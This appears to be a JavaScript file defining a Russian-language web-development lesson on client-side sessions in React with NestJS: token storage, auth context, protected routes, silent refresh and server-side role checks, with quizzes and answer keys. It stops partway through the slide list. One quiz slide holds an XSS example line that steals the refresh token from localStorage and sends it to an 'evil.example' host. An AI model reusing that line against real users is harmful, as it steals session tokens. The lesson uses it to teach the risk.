/* NestJS #15. Сессия на клиенте
   Переделан 27.11 ночью по образцу TypeScript #1 и порядку слайдов docs/STANDARD.md §2.6.0.
   23.12 (Кирилл: «чтобы темы понятно разбирались даже для новичка», «особенно на этапе объяснения с картинкой»): код тем взят
   из решения домашнего задания (teacher/homework-solution/web/src), у каждой темы 3 минуты разбора; «без кода» без светофора;
   «жизнь сессии» после темы об обновлении токена (в ней шаги обновления); выход на сервере стал необязательной проверкой.
   01.01.2027: вместо набора кода проект урока «Отель, который помнит», домашнее задание по ступени 4 (docs/PRACTICE.md). */
(() => {
  const CODE = 'async function request(method, path, body, retry = true) {\n  const access = getAccess();            // из localStorage\n  const headers = access\n    ? { Authorization: "Bearer " + access } : {};\n  const res = await fetch(API + path, { method, headers, body });\n  if (res.status === 401 && access) {\n    if (retry && (await refreshOnce()))   // новая пара?\n      return request(method, path, body, false);\n    setSession(null);                    // сессии нет\n    dispatchEvent(new Event("auth:expired"));\n  }\n  if (!res.ok) throw new ApiError(res.status, res.statusText);\n  return res.json();\n}';
  // url — адресная строка; store — [access, refresh] в localStorage (EMPTY — ключа нет); net — [метод, адрес, статус, класс]
  const EMPTY = 'пусто';
  const P = [
    { line: [], url: '/admin  →  /login', store: [EMPTY, EMPTY], net: [], res: 'state.from = "/admin": адрес запомнили', say: 'Открыли /admin без входа. RequireAuth не рисует страницу: он отправляет на /login и запоминает, куда человек шёл.', term: 'Navigate — перенаправление' },
    { line: [], url: '/login  →  /admin', store: ['eyJhbGci… (15 мин)', 'kQ9x… (7 дней)'], net: [['POST', '/auth/login', '200', 'ok'], ['GET', '/me', '200', 'ok']], res: 'вошли и вернулись на /admin', say: 'Вход вернул пару токенов, кладём её в localStorage. navigate(from) ведёт туда, откуда выгнали. RequireAuth спрашивает /me: кто это.', term: 'session — сессия' },
    { line: [2, 3, 4], url: '/admin  (F5)', store: ['eyJhbGci… (15 мин)', 'kQ9x… (7 дней)'], net: [['GET', '/me', '200', 'ok']], res: 'после F5 вход на месте', say: 'F5 стирает состояние React, а localStorage остаётся. request берёт access оттуда и ставит в заголовок.', term: 'localStorage — хранилище браузера' },
    { line: [6, 7, 8], url: '/  (через 16 минут)', store: ['eyJ…новый', 'Pp2m…новый'], net: [['GET', '/notes', '401', 'bad'], ['POST', '/auth/refresh', '200', 'work'], ['GET', '/notes', '200', 'ok']], res: 'пользователь ничего не заметил', say: 'access истёк, сервер ответил 401. Клиент сам меняет refresh на новую пару и повторяет запрос один раз: retry = false.', term: 'silent refresh — тихое обновление' },
    { line: [7], url: '/  (два запроса сразу)', store: ['eyJ…новый', 'Zt8c…новый'], net: [['GET', '/me', '401', 'bad'], ['GET', '/notes', '401', 'bad'], ['POST', '/auth/refresh', '200', 'work'], ['GET', '/me', '200', 'ok'], ['GET', '/notes', '200', 'ok']], res: 'один refresh на всех', say: 'Два 401 одновременно, а refresh один: оба ждут общий Promise. Второй refresh пришёл бы со старым токеном и получил 401.', term: 'race condition — гонка' },
    { line: [9, 10], url: '/  →  /login', store: [EMPTY, EMPTY], net: [['GET', '/me', '401', 'bad'], ['POST', '/auth/refresh', '401', 'bad']], res: 'Сессия истекла, войдите снова', err: true, say: 'refresh тоже не подошёл: прошла неделя или вышли на другом устройстве. Чистим токены, событие auth:expired ведёт на вход.', term: 'auth:expired — сессия кончилась' },
    { line: [], url: '/  →  /login', store: [EMPTY, EMPTY], net: [['POST', '/auth/logout', '204', 'ok']], res: 'вышли, и сервер это знает', say: '«Выйти»: сначала сервер удаляет refresh из базы, потом чистим localStorage и кэш запросов. Украденным refresh больше не войти.', term: 'logout — выход' },
  ];

  window.LESSON = {
    track: 'nest', n: 15, title: 'Сессия на клиенте', standard: 2,
    methods: ['localStorage', 'createContext', 'useContext', 'Navigate', 'useLocation', 'useNavigate', 'Outlet', 'NavLink', 'removeQueries', 'staleTime', 'dispatchEvent'],
    materials: {
      joint: { title: 'Практика: вход на странице', files: ['TASK.ts', 'web/src/api.ts', 'web/src/auth.tsx', 'web/src/App.tsx', 'web/src/pages/LoginPage.tsx', 'web/src/pages/NotesPage.tsx', 'web/src/main.tsx', 'api/src/setup.ts'] },
      solo: { title: 'Дополнительно: регистрация в дневнике', files: ['TASK.ts', 'web/src/auth.tsx', 'web/src/App.tsx', 'web/src/pages/LoginPage.tsx', 'web/src/pages/DiaryPage.tsx'] },
      homework: { title: 'Домашнее задание: защищённые страницы', files: ['TASK.ts', 'web/src/api.ts', 'web/src/auth.tsx', 'web/src/App.tsx', 'web/src/pages/Layout.tsx', 'web/src/pages/LoginPage.tsx', 'web/src/pages/NotesPage.tsx', 'web/src/types.ts'] },
    },
    platform: {
      homework: `«Защищённые страницы»

Приложение заметок с входом. Сейчас токен один: через 15 минут он истекает, и человека выкидывает посреди работы. Админку видят все, а после входа попадаешь не туда, куда шёл. Вы это исправите: страница сама продлит вход, вернёт на нужный адрес и по-настоящему выйдет.

Как делать:
1. Скачайте homework.zip и распакуйте. Откройте папку в VS Code. В ней две папки: api (готова) и web (пишете вы).
2. Терминал 1: cd api, npm install, npm run db:reset, npm start.
3. Терминал 2: cd web, npm install, npm run dev. Откройте http://localhost:5173.
4. Делайте шаги из TASK.ts по порядку. Сравнивайте строки в консоли браузера (F12) с «Проверка:».
5. Проверка типов: в папке web команда npm run check, должно быть 0 ошибок.

Что нужно сделать (7 шагов):
• ссылка «Админка» только для админа;
• после входа вернуть туда, куда человек шёл;
• «Нет доступа» тому, кто набрал адрес админки сам;
• хранить два токена;
• тихо обновить истёкший токен, один раз на все запросы;
• выход на сервере и «Сессия истекла», если обновить не вышло;
• удаление заметки, которое сработает, даже если токен истёк.

Шаги описывают результат, а способ вы выбираете сами: всё нужное было на уроке.

В конце TASK.ts письменно ответьте на 3 вопроса.
Если что-то забыли: презентация урока или шпаргалка SUMMARY.md в архиве.`,
    },

    cover: {
      goals: [
        // третье значение — главное по теме одной строкой: его учитель открывает в итоге урока (docs/STANDARD.md §2.6.3)
        ['Сохранить токен в браузере', 'store', '`localStorage` переживает F5, токен уходит в заголовке `Authorization`'],
        ['Держать сессию в контексте React', 'context', '`useState(getToken)` читает токен при старте, выход чистит кэш'],
        ['Закрыть страницы от тех, кто не вошёл', 'guard', '`RequireAuth` ведёт на `/login` и запоминает адрес в `state.from`'],
        ['Обновить истёкший токен незаметно для человека', 'refresh', 'На 401 один общий `refreshOnce` и один повтор, не вышло: на вход'],
        ['Отличить скрытую страницу от защиты данных', 'security', 'Скрытая страница это удобство, данные защищает `@Roles` на сервере'],
      ],
    },
    end: {
      next: 'NestJS #16: финальный хакатон, безопасный FullStack своими руками.',
    },

    // «Без кода» (шаблон движка scene): абонемент спортзала. Абонемент в кошельке переживает уход домой (токен в localStorage
    // переживает F5), без него не пускают (RequireAuth), короткий абонемент касса продлевает сама по годовому договору
    // (access продлевают по refresh). Последний шаг переводит это на React
    scene: { main: { steps: [
      { art: 'stamps', label: 'Абонемент', title: 'АБОНЕМЕНТ', n: 3, tick: true, say: 'На кассе спортзала вам выдали абонемент. Он лежит в кошельке: ушли домой, пришли завтра, и он всё ещё с вами.' },
      { art: 'doors', label: 'Без абонемента', gate: true, items: ['Зал'], open: [], text: 'НЕТ ВХОДА', say: 'Без абонемента в зал не пускают. Вас отправляют на кассу, а после неё ведут туда, куда вы шли.' },
      { art: 'board', label: 'Продлили сами', screen: true, title: 'АБОНЕМЕНТ', rows: [['был до', '10:15'], ['продлён до', '10:30'], ['продлила', 'касса']], say: 'Срок абонемента кончился посреди тренировки. Касса сама продлила его по вашему годовому договору, и вы ничего не заметили.' },
      { art: 'editor', label: 'В браузере', ok: true, lines: ['localStorage', '<RequireAuth>', 'refreshOnce()'], bad: [3, 0, 13], tip: 'тихо продлить', say: 'В React так же: токен лежит в localStorage, RequireAuth не пускает без него, refreshOnce тихо получает новый.' },
    ], sum: 'Токен лежит в браузере, без него страницы закрыты, истёк: тихо получаем новый.', term: 'session — сессия: время, пока вы вошли' } },

    views: {
      // Жизнь сессии: адрес, localStorage и вкладка Network по шагам
      session(s, st, h) {
        const i = Math.max(0, Math.min(st.step || 0, P.length - 1)), t = P[i];
        const store = ['access', 'refresh'].map((k, n) => '<div class="ss-key' + (t.store[n] === EMPTY ? ' empty' : '') + '"><span>' + k + '</span><b>' + h.esc(t.store[n]) + '</b></div>').join('');
        const net = t.net.length ? t.net.map(([m, u, c, cls]) => '<tr class="' + cls + '"><td>' + m + '</td><td>' + h.esc(u) + '</td><td>' + c + '</td></tr>').join('') : '<tr><td colspan="3">запросов нет</td></tr>';
        return '<div class="pair ns-pair"><div class="pane left"><div class="pane-heading"><span>web/src/api.ts</span><span>ШАГ ' + (i + 1) + ' / ' + P.length + '</span></div>' + h.codeWindow(CODE, { active: t.line, caption: 'api.ts' }) + h.stepButtons(i, P.length) + '</div>'
          + '<div class="pane right"><div class="mem-step">' + h.rich(t.say) + h.term(t.term) + '</div>'
          + '<div class="jt-req"><span class="caps">адрес</span><b>localhost:5173' + h.esc(t.url) + '</b></div>'
          + '<div class="ss-store"><span class="caps">localStorage</span>' + store + '</div>'
          + '<div class="db-table fs-net"><span class="caps">F12 → Network</span><table><thead><tr><th>метод</th><th>адрес</th><th>статус</th></tr></thead><tbody>' + net + '</tbody></table></div>'
          + '<div class="ns-res' + (t.err ? ' err' : '') + '"><span class="caps">итог</span><b>' + h.esc(t.res) + '</b></div></div></div>';
      },
    },

    slides: [
      { self: 'Тема урока: сессия в браузере. Сегодня страница сама хранит токен, держит вход в контексте, закрывает страницы без входа, тихо обновляет истёкший токен, и вы увидите, почему скрытая страница ещё не защита.\n\nНа обложке пять умений: в конце урока проверьте по ним себя.',
        type: 'cover', section: 'Начало', minutes: 1, notes: 'Прочитайте вслух пять пунктов. Связь: токены уроков 12 и 13 сегодня приходят на страницу из урока 14.' },
      { self: 'Разминка по уроку NestJS #14: fetch не бросает ошибку на коды 400 и 401, статус проверяем сами через res.ok.\n\nСегодня по ответу 401 страница будет сама обновлять токен.',
        type: 'quiz', vote: true, tag: 'разминка', section: 'Разминка', title: 'Вспомним <em>fetch</em>', file: 'web/src/api.ts', lead: 'Урок NestJS #14: res.ok.', minutes: 2,
        code: 'const res = await fetch(API + "/notes", { headers });\n// токен истёк: сервер ответил 401', question: 'Что сделает fetch?',
        choices: ['Вернёт res со status 401', 'Бросит ошибку', 'Сам обновит токен', 'Перезагрузит страницу'], correct: 0,
        explain: 'fetch бросает ошибку только при сбое сети. На 401 он вернёт ответ, и статус проверяем сами.', notes: 'Голосование. Мостик: сегодня именно этот 401 станет сигналом «обнови токен».' },
      { self: 'Разминка по уроку NestJS #12: refresh обменивают на новую пару, а старый удаляют. Повторно он не сработает.\n\nСегодня этот обмен страница будет делать сама.',
        type: 'quiz', vote: true, tag: 'разминка', section: 'Разминка', title: 'Вспомним <em>refresh</em>', file: 'тело запроса', lead: 'Урок NestJS #12: два токена.', minutes: 2,
        code: '// POST /auth/refresh\n{ "refreshToken": "kQ9…" }', question: 'Что вернёт сервер?',
        choices: ['Новую пару, старый refresh удалён', 'Тот же access', 'Только refresh', 'Пароль'], correct: 0,
        explain: 'Сервер находит refresh в базе, удаляет его и выдаёт новую пару. Это ротация: каждый refresh срабатывает один раз.', notes: 'Голосование. Напомните сроки: access 15 минут, refresh 7 дней.' },
      { self: 'Сессия похожа на абонемент в спортзал. Он лежит в кошельке и переживает уход домой. Без него в зал не пускают. Кончился срок: касса продлевает его сама по годовому договору, и вы не замечаете.\n\nВ браузере так же: токен лежит в localStorage, RequireAuth не пускает без него, refreshOnce тихо получает новый.\n\nЛистайте шаги кнопкой «Следующий шаг».',
        type: 'scene', demo: 'main', id: 'life', tag: 'без кода', section: 'Идея', title: 'Сессия: <em>браузер помнит вход</em>',
        lead: 'Токен хранится, проверяется и продлевается.', minutes: 2, notes: 'Без кода. На первом шаге спросите: «а если абонемент только в голове, пустят завтра?» Это токен в useState: F5 его стирает. На третьем: абонемент на 15 минут это access, годовой договор это refresh.' },
      { self: 'Проверьте себя до объяснения: вошли, получили accessToken, сохранили в useState и нажали F5. Что будет?', type: 'quiz', vote: true,
        tag: 'как думаете', section: 'Токен', title: 'Где <em>токен</em>?', file: 'web/src/pages/LoginPage.tsx', lead: 'Вошли и нажали F5.', minutes: 2,
        code: 'const [token, setToken] = useState<string | null>(null);\n\nonSuccess: (data) => setToken(data.accessToken)\n\n// F5 …',
        question: 'Что будет после F5?',
        choices: ['Токен пропал: снова вход', 'Токен остался в useState', 'Браузер сам отправит токен', 'Сервер вспомнит пользователя'], correct: 0,
        explain: 'Состояние React живёт до перезагрузки. Чтобы пережить F5, токен кладут в localStorage и читают оттуда при старте.',
        notes: 'Голосование до объяснения. Покажите вживую: войдите, нажмите F5.' },
      { self: 'На уроке 12 токен копировали в Thunder Client руками. Теперь его хранит сама страница.\n\ngetToken читает токен из localStorage. Это хранилище браузера из уроков JavaScript: строки по ключу, они живут и после F5, и после закрытия вкладки. setToken после входа кладёт токен, при выходе удаляет.\n\nrequest() добавляет токен к каждому запросу в заголовке Authorization: слово Bearer, пробел и токен. Так его ждёт JwtGuard.\n\nЦена localStorage: его прочитает любой скрипт на странице. Есть другое место: cookie, маленькая запись, которую браузер сам прикладывает к запросам. Cookie с отметкой httpOnly скрипты не видят вовсе, но её ставит сервер, это отдельная настройка.',
        id: 'store', focus: [[1, 1], [3, 6], [9, 10]], type: 'theory', tag: 'тема 1 из 5', section: 'Токен', title: 'Где <em>хранить</em> токен',
        lead: 'Раньше Thunder Client, теперь сама страница.', minutes: 3, file: 'web/src/api.ts',
        code: 'export const getToken = () => localStorage.getItem("token");\n\nexport function setToken(token: string | null) {\n  if (token) localStorage.setItem("token", token); // вошли\n  else localStorage.removeItem("token");           // вышли\n}\n\n// внутри request(): токен уходит с каждым запросом\nconst token = getToken();\nif (token) headers.Authorization = "Bearer " + token;',
        items: [['getToken', 'Читает токен, он переживает F5.', 'localStorage — хранилище браузера'], ['setToken', 'Вошли: кладём. Вышли: удаляем.', 'setItem / removeItem — положить / убрать'], ['Bearer', 'Bearer, пробел, токен: так ждёт JwtGuard.', 'Authorization — заголовок с токеном']],
        notes: 'Откройте DevTools: Application → Local Storage, после входа там ключ token. Спросите, где класс уже видел localStorage (список дел в JavaScript). Частая ошибка: забыли пробел после Bearer, сервер отвечает 401.' },
      { self: 'Проверьте себя: на страницу попал чужой скрипт. Чем опасен localStorage?', type: 'quiz', vote: true, tag: 'проверка', section: 'Токен',
        title: 'Чужой <em>скрипт</em>', file: 'чужой скрипт', lead: 'На странице чужой код (XSS).', minutes: 2,
        code: '// на страницу попал чужой скрипт (XSS)\nconst stolen = localStorage.getItem("refresh");\nfetch("https://evil.example/steal?t=" + stolen);',
        question: 'Чем опасен localStorage?', choices: ['Чужой скрипт прочитает токены', 'Он стирается после F5', 'Сервер его видит', 'Ничем'], correct: 0,
        explain: 'Всё, что читает JS страницы, прочитает и чужой скрипт. Поэтому access живёт 15 минут, а refresh срабатывает один раз.', notes: 'Голосование. XSS: на страницу попал чужой JS. React экранирует текст, поэтому не вставляйте чужой HTML через dangerouslySetInnerHTML.' },
      { self: 'Проверьте себя до объяснения: Айпери вышла, на том же компьютере вошёл Бекзат и видит заметки Айпери. Почему?', type: 'quiz', vote: true,
        tag: 'как думаете', section: 'Контекст', title: 'Чужие <em>заметки</em>', file: 'web/src/auth.tsx', lead: 'Один компьютер, двое.', minutes: 1,
        code: 'function logout() {\n  setToken(null);\n  navigate("/login");\n}\n// React Query: ["notes"] лежит в кэше',
        question: 'Почему Бекзат видит заметки Айпери?', choices: ['Кэш запросов не очищен', 'Токен не удалён', 'Сервер отдал чужие', 'Браузер запомнил'],
        correct: 0, explain: 'Сервер отдал бы Бекзату только его заметки. Но страница показывает старый ответ из кэша React Query. При выходе кэш чистят.',
        notes: 'Голосование до объяснения, быстро: минута.' },
      { self: 'Вошли мы или нет, знает одно место: AuthProvider. Это тот же контекст, что в React #9, только внутри токен и две функции, login и logout. Любая страница берёт их через useAuth().\n\nuseState(getToken) без скобок после getToken: React вызовет функцию один раз при старте и прочитает localStorage. Поэтому после F5 вход на месте.\n\nlogout удаляет токен и вызывает queryClient.removeQueries(): React Query забывает все ответы сервера. Следующий человек за этим компьютером не увидит чужих заметок.',
        id: 'context', focus: [[4, 4], [8, 11], [12, 13]], type: 'theory', tag: 'тема 2 из 5', section: 'Контекст', title: 'Сессия <em>в контексте</em>',
        lead: 'Контекст из React #9, про вход.', minutes: 3, file: 'web/src/auth.tsx',
        code: 'type Props = { children: ReactNode };\nexport function AuthProvider({ children }: Props) {\n  const queryClient = useQueryClient();\n  const [token, setTokenState] = useState(getToken); // F5\n  const login = (t: string) => {\n    setToken(t); setTokenState(t);\n  };\n  const logout = () => {\n    setToken(null); setTokenState(null);\n    queryClient.removeQueries();   // забыть ответы прошлого\n  };\n  return <AuthContext.Provider value={{ token, login, logout }}>\n    {children}</AuthContext.Provider>;\n}',
        items: [['useState(getToken)', 'Читает localStorage при старте.', 'lazy init — значение из функции'], ['logout', 'Удаляет токен и чистит кэш запросов.', 'removeQueries — очистить кэш'], ['Provider', 'Любая страница знает, вошли ли.', 'context — контекст React']],
        notes: 'Свяжите с React #9: тот же Provider и свой хук useAuth. Спросите: «почему setToken и setTokenState вызываем оба?» Первый пишет в localStorage, второй перерисовывает страницу.' },
      { self: 'Попробуйте сами: вход переживает F5, выход чистит кэш.', type: 'try', tag: 'пропуски', section: 'Контекст', title: 'Вход и <em>выход</em>',
        lead: 'Скажите, что вписать вместо ___. Потом откроем решение.', minutes: 2,
        code: [['задача', '// после F5 вход на месте\n// при выходе чужие данные\n// не показываются']], file: 'web/src/auth.tsx',
        task: 'Что вписать вместо каждого ___?',
        how: 'const [token, setTokenState] = useState(___);\nconst logout = () => {\n  setToken(null); setTokenState(null);\n  queryClient.___();\n};',
        answer: 'const [token, setTokenState] = useState(getToken);\nconst logout = () => {\n  setToken(null); setTokenState(null);\n  queryClient.removeQueries();\n};',
        lines: [['getToken', 'функция: прочитать localStorage при старте.'], ['removeQueries', 'очистить кэш запросов.']],
        notes: 'Доп. вопрос: «а useState(getToken())?» Тоже работает, но читает localStorage при каждой отрисовке.' },
      { self: 'Проверьте себя до объяснения: пользователь не вошёл и открыл /admin. Что должно случиться?', type: 'quiz', vote: true, tag: 'как думаете',
        section: 'Страницы', title: 'Закрытая <em>страница</em>', file: 'адресная строка', lead: '/admin без входа.', minutes: 1,
        code: '// пользователь не вошёл\n// открыл http://localhost:5173/admin', question: 'Что должно случиться?',
        choices: ['На /login, после входа обратно', 'Пустая страница', 'Ошибка 401 на экране', 'На главную'], correct: 0,
        explain: 'Страницу без входа не рисуем: отправляем на /login и запоминаем адрес. После входа возвращаем туда, куда человек шёл.',
        notes: 'Голосование до объяснения, быстро: минута.' },
      { self: 'RequireAuth охраняет страницы, как JwtGuard охраняет маршруты на сервере. Нет токена: Navigate сразу отправляет на /login и кладёт в state.from адрес, куда человек шёл. replace нужен, чтобы кнопка «Назад» не вернула на закрытую страницу.\n\nТокен есть, но жив ли он? useMe спрашивает сервер GET /me, а пока ответа нет, страница пишет «Проверяем вход…».\n\nВ App.tsx RequireAuth оборачивает страницу, которую надо закрыть.',
        id: 'guard', focus: [[6, 7], [5, 8], [12, 14]], type: 'theory', tag: 'тема 3 из 5', section: 'Страницы', title: 'Закрытые <em>страницы</em>',
        lead: 'RequireAuth охраняет страницы, как JwtGuard маршруты.', minutes: 3, file: 'web/src/auth.tsx',
        code: 'type Props = { children: ReactNode };\nexport function RequireAuth({ children }: Props) {\n  const { token } = useAuth();\n  const location = useLocation();   // где человек сейчас\n  const me = useMe();               // GET /me: кто это?\n  if (!token) return <Navigate to="/login" replace\n    state={{ from: location.pathname }} />;\n  if (me.isPending) return <p>Проверяем вход…</p>;\n  return <>{children}</>;\n}\n\n// App.tsx: заметки только после входа\n<Route path="/" element={\n  <RequireAuth><NotesPage /></RequireAuth>} />',
        items: [['Navigate', 'Нет токена: на /login, адрес в state.from.', 'redirect — перенаправление'], ['/me', 'Токен есть, но жив ли?', 'session check — проверка входа'], ['Route', 'Обёртка вокруг страницы, которую закрываем.', 'protected route — закрытый маршрут']],
        notes: 'Покажите DevTools: Application → Local Storage, удалите token и обновите страницу: вас перекинет на /login. В практике урока сервер отвечает на /auth/me, в домашнем задании на /me: адрес смотрите в api.ts.' },
      { self: 'Проверьте себя: вошли на /login, а пришли туда с /admin. Куда вести после входа?\n\nНа странице входа бывает и вторая строка: кто уже вошёл, того Navigate сразу уводит на главную. После login() вы уже вошли, и она сработает первой. Поэтому ей нужен тот же from: Navigate to={from}.', type: 'quiz', vote: true, tag: 'проверка', section: 'Страницы',
        title: 'Куда <em>вернуть</em>?', file: 'web/src/pages/LoginPage.tsx', lead: 'Пришли с /admin.', minutes: 2,
        code: '// LoginPage после успешного входа\nconst from = location.state?.from ?? "/";\nnavigate(from, { replace: true });\n// на /login пришли с /admin',
        question: 'Куда поведёт navigate?', choices: ['На /admin', 'На /', 'На /login', 'Никуда'], correct: 0,
        explain: 'RequireAuth запомнил адрес в state.from. После входа ведём туда, куда человек шёл. На / ведём, только если адреса нет.', notes: 'Голосование. Потом спросите: «а если в LoginPage есть строка: кто вошёл, тому Navigate на главную?» Она сработает сразу после login() и перебьёт navigate(from). Ей нужен тот же from. Дома на это наступят многие.' },
      { self: 'Проверьте себя до объяснения: три запроса сразу получили 401, токен истёк. Сколько раз обновлять токен?', type: 'quiz', vote: true,
        tag: 'как думаете', section: 'Обновление', title: 'Три <em>401</em>', file: 'F12 → Network', lead: 'Токен истёк у трёх запросов.', minutes: 2,
        code: 'GET  /me      401\nGET  /notes   401\nPOST /notes   401', question: 'Сколько раз обновлять?',
        choices: ['Один раз: общий Promise', 'Три раза', 'Ни разу: сразу на вход', 'По одному через секунду'], correct: 0,
        explain: 'Три refresh подряд сломают ротацию: второй и третий придут со старым refresh и получат 401. Делаем один общий refresh, остальные ждут его.',
        notes: 'Голосование до объяснения. Напомните разминку: refresh срабатывает один раз.' },
      { self: 'С одним токеном на 401 остаётся только выйти: так сделано в практике урока. С парой токенов сначала пробуем обновить access, и человек ничего не замечает.\n\nrequest() получил 401, а токен был: вызывает refreshOnce и повторяет запрос с retry = false. Второго круга нет.\n\nrefreshOnce вызывает doRefresh: он отправляет POST /auth/refresh и кладёт новую пару в localStorage. Это отдельный fetch, не через request: request на 401 сам ждёт обмен, и обмен ждал бы сам себя вечно. Первый 401 запускает обмен, остальные ждут тот же Promise: три 401 дают один refresh. finally обнуляет refreshing, когда обмен закончился: следующий 401 через 15 минут начнёт новый.\n\nrefresh тоже не подошёл: чистим токены и отправляем событие auth:expired. Его слушает AuthProvider: addEventListener в useEffect (React #14). Он выходит, и на странице входа надпись «Сессия истекла».',
        id: 'refresh', focus: [[9, 11], [1, 7], [12, 13]], type: 'theory', tag: 'тема 4 из 5', section: 'Обновление', title: 'Тихое <em>обновление</em>',
        lead: 'На 401 сначала обновляем токен, потом выходим.', minutes: 3, file: 'web/src/api.ts',
        code: 'let refreshing: Promise<boolean> | null = null;\n// doRefresh(): POST /auth/refresh, пара в localStorage\nfunction refreshOnce() {\n  if (!refreshing) refreshing = doRefresh()\n    .finally(() => (refreshing = null));\n  return refreshing;       // все 401 ждут один Promise\n}\n// request(): сервер не принял access\nif (res.status === 401 && access) {\n  if (retry && (await refreshOnce()))\n    return request(method, path, body, false); // повтор\n  setSession(null);                  // refresh не подошёл\n  dispatchEvent(new Event("auth:expired"));\n}',
        items: [['Один повтор', 'Обновили и повторили с retry = false.', 'retry — повтор'], ['Общий Promise', 'Три 401, один refresh.', 'race condition — гонка запросов'], ['Не вышло', 'Чистим токены, страница входа.', 'fallback — запасной путь']],
        notes: 'Так работают перехватчики axios в настоящих проектах. Мы пишем руками, чтобы понять. Спросите: «что будет без retry = false, если сервер отвечает 401 всегда?» Бесконечный круг. Скажите вслух: doRefresh это свой fetch. Отправили обмен через request, и при плохом refresh страница молча замрёт: обмен ждёт сам себя.' },
      { self: 'Попробуйте сами: на 401 один раз обновить токен и повторить запрос.', type: 'try', tag: 'пропуски', section: 'Обновление',
        title: 'Повторите <em>запрос</em>', lead: 'Скажите, что вписать вместо ___. Потом откроем решение.', minutes: 2,
        code: [['задача', '// 401: обновить токен\n// и повторить запрос один раз\n// не вышло: выход']], file: 'web/src/api.ts',
        task: 'Что вписать вместо каждого ___?',
        how: 'if (res.status === 401 && access) {\n  if (retry && (await ___()))\n    return request(method, path, body, ___);\n  setSession(null);\n}',
        answer: 'if (res.status === 401 && access) {\n  if (retry && (await refreshOnce()))\n    return request(method, path, body, false);\n  setSession(null);\n}',
        lines: [['refreshOnce()', 'один общий refresh.'], ['false', 'повтор без нового refresh: без круга.']],
        notes: 'Доп. вопрос: «а 401 на самом /auth/login?» Это неверный пароль: токена не было, обновлять нечего. Поэтому в условии && access.' },
      { self: 'Пройдите по шагам жизнь сессии: закрытая страница без входа, вход и возврат, F5, истёкший access и тихое обновление, два запроса сразу, истёкший refresh и выход.', type: 'session', tag: 'жизнь сессии', section: 'Обновление', title: 'Жизнь <em>сессии</em>', lead: 'Нажимайте «Следующий шаг»: адрес, localStorage и Network.', minutes: 2, steps: P.length, notes: 'Это все темы урока одной лентой. На практике откройте DevTools → Application → Local Storage и Network и увидите то же самое.' },
      { self: 'Проверьте себя: кнопка «Выйти» удаляет токены и ведёт на вход. Что забыли?', type: 'quiz', vote: true, tag: 'проверка', optional: true,
        section: 'Обновление', title: 'Кнопка <em>«Выйти»</em>', file: 'web/src/auth.tsx', lead: 'Выход только в браузере.', minutes: 2,
        code: 'function logout() {\n  localStorage.removeItem("access");\n  localStorage.removeItem("refresh");\n  navigate("/login");\n}',
        question: 'Что забыли?', choices: ['Сказать серверу и почистить кэш', 'Ничего: токенов нет', 'Перезагрузить страницу', 'Удалить cookie'], correct: 0,
        explain: 'Если refresh украли раньше, им всё ещё можно войти: сервер о выходе не знает. Нужен POST /auth/logout, а кэш покажет данные прошлого пользователя.',
        notes: 'Голосование, если осталось время. Это шаг 6 домашнего задания: выход сначала на сервере.' },
      { self: 'Проверьте себя до объяснения: кнопку «Админка» скрыли для обычных пользователей. Админка защищена?', type: 'quiz', vote: true, tag: 'как думаете',
        section: 'Клиент и сервер', title: 'Скрыли <em>кнопку</em>', file: 'web/src/auth.tsx', lead: 'RequireRole на странице.', minutes: 1,
        code: 'function RequireRole({ role, children }) {\n  const me = useMe();\n  if (me.data?.role !== role) return <p>Нет доступа</p>;\n  return children;\n}',
        question: 'Админка защищена?', choices: ['Нет: запрос пошлют из консоли', 'Да, полностью', 'Да, если ещё скрыть ссылку', 'Только от user'], correct: 0,
        explain: 'Скрытая кнопка не мешает отправить запрос из консоли или curl. Защищает только сервер: @Roles и проверка владельца.',
        notes: 'Голосование до объяснения, быстро: минута.' },
      { self: 'RequireRole показывает «Нет доступа» всем, у кого не та роль. Это удобство: человек не видит лишнего.\n\nНо любой может открыть консоль (F12) и отправить запрос руками, мимо всех кнопок. Данные спасает только сервер: @Roles("admin") из урока 13 ответит 403.\n\nПравило: всё, что на клиенте, можно обойти.',
        id: 'security', focus: [[2, 7], [9, 12], [13, 13]], type: 'theory', tag: 'тема 5 из 5', section: 'Клиент и сервер',
        title: 'Роль на клиенте: <em>не защита</em>', lead: 'Данные всё ещё на сервере.', minutes: 3, file: 'web/src/auth.tsx',
        code: 'type RoleProps = { role: Role; children: ReactNode };\nfunction RequireRole({ role, children }: RoleProps) {\n  const me = useMe();\n  if (me.data?.role !== role)\n    return <p className="forbidden">Нет доступа</p>;\n  return <>{children}</>;\n}\n\n// но любой может открыть консоль (F12):\nconst t = localStorage.getItem("access");\nfetch("http://localhost:3000/api/admin/users",\n  { headers: { Authorization: "Bearer " + t } });\n// сервер ответит 403: там стоит @Roles',
        items: [['RequireRole', 'Удобство: лишнего не видно.', 'UX — удобство'], ['Консоль', 'Запрос мимо любой кнопки.', 'DevTools — инструменты браузера'], ['@Roles', 'Сервер отвечает 403: данные целы.', 'never trust the client — не доверять клиенту']],
        notes: 'Свяжите с уроком 13: RolesGuard это настоящая защита. Покажите вживую: войдите как user и отправьте этот fetch из консоли.' },
      { self: 'Проверьте себя: кнопку «Удалить» видит только админ, а на сервере у маршрута нет @Roles. Айпери с ролью user отправила из консоли запрос на удаление чужой заметки. Что ответит сервер?', type: 'quiz', vote: true, tag: 'проверка',
        section: 'Клиент и сервер', title: 'Забыли <em>@Roles</em>', file: 'сервер и консоль', lead: 'Кнопку «Удалить» видит только админ.', minutes: 2,
        code: '// сервер: notes.controller.ts\n@Delete(":id")                  // @Roles нет\nremove(@Param("id", ParseIntPipe) id: number) {\n  return this.notes.remove(id);\n}\n\n// Айпери (роль user) в консоли, заметка 5 чужая:\nconst t = localStorage.getItem("access");\nfetch("http://localhost:3000/api/notes/5", {\n  method: "DELETE",\n  headers: { Authorization: "Bearer " + t } });',
        question: 'Что ответит сервер?', choices: ['200: заметка удалена', '403: нет прав', '401: нужен вход', 'Ничего: кнопки нет'], correct: 0,
        explain: 'Токен у Айпери настоящий, JwtGuard её пропустил. @Roles на маршруте нет, и сервер удалил чужую заметку. Скрытая кнопка здесь ничего не меняет.',
        notes: 'Голосование. Многие выберут 403: спросите, кто бы его вернул. Без @Roles на сервере некому.' },
      { self: 'Типичные ошибки. Прочитайте, что хотели и что получилось, и ответьте на вопрос до того, как откроете исправление.', type: 'bugs', tag: 'отладка',
        section: 'Ошибки', title: 'Почему <em>не так</em>?', lead: 'Ошибки сессии в браузере.', minutes: 3, notes: 'Каждую легко повторить вживую.' },
